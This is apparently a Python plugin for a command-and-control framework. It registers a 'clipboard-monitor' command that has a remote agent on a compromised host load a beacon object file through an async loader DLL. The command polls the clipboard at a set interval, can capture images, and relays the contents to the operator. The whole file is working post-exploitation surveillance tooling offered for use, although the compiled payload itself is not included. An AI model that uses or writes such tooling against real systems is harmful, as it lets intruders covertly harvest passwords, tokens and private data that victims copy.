import conquest
import os.path 

ASYNC_DLL = conquest.resources_root() + "/async-bof-loader/dist/async-bof.dll"
EXPORT_FUNC = "Run"

# Only register async commands if the DLL exists
if not os.path.exists(ASYNC_DLL):
    raise FileNotFoundError(f"Async BOF DLL not found: {ASYNC_DLL}")

SCRIPT_DIR = os.path.dirname(__file__)

cmd_clipboardMonitor = (
    conquest.createCommand(name="clipboard-monitor", description="Monitor and output clipboard changes to the agent console.", example="clipboard-monitor --interval 2", 
                           message="Tasked agent to monitor for clipboard changes.", mitre=["T1115"])
            .addFlagInt("--interval", "interval", "Polling interval in seconds (default: 5).", False, 5)
            .addFlagBool("--capture-images", "capture-images", "Warning: Capturing large screenshots might cause BOF output to block and prevent agent wake-up.")
            .setHandler(lambda agentId, cmdline, args: (
                interval := conquest.get_int(args, 0),
                captureImg := conquest.get_bool(args, 1),

                bof := os.path.join(SCRIPT_DIR, "clipboard-monitor.x64.o"),
                params := conquest.bof_pack("ii", [
                    interval,           # i: Polling interval
                    int(captureImg)     # i: Capture images
                ]),

                conquest.execute_alias(agentId, cmdline, f"dll {ASYNC_DLL} {EXPORT_FUNC} {conquest.async_bof_pack(bof, params)}") if os.path.exists(bof)
                else conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)
            ))
).registerToGroup("situational awareness")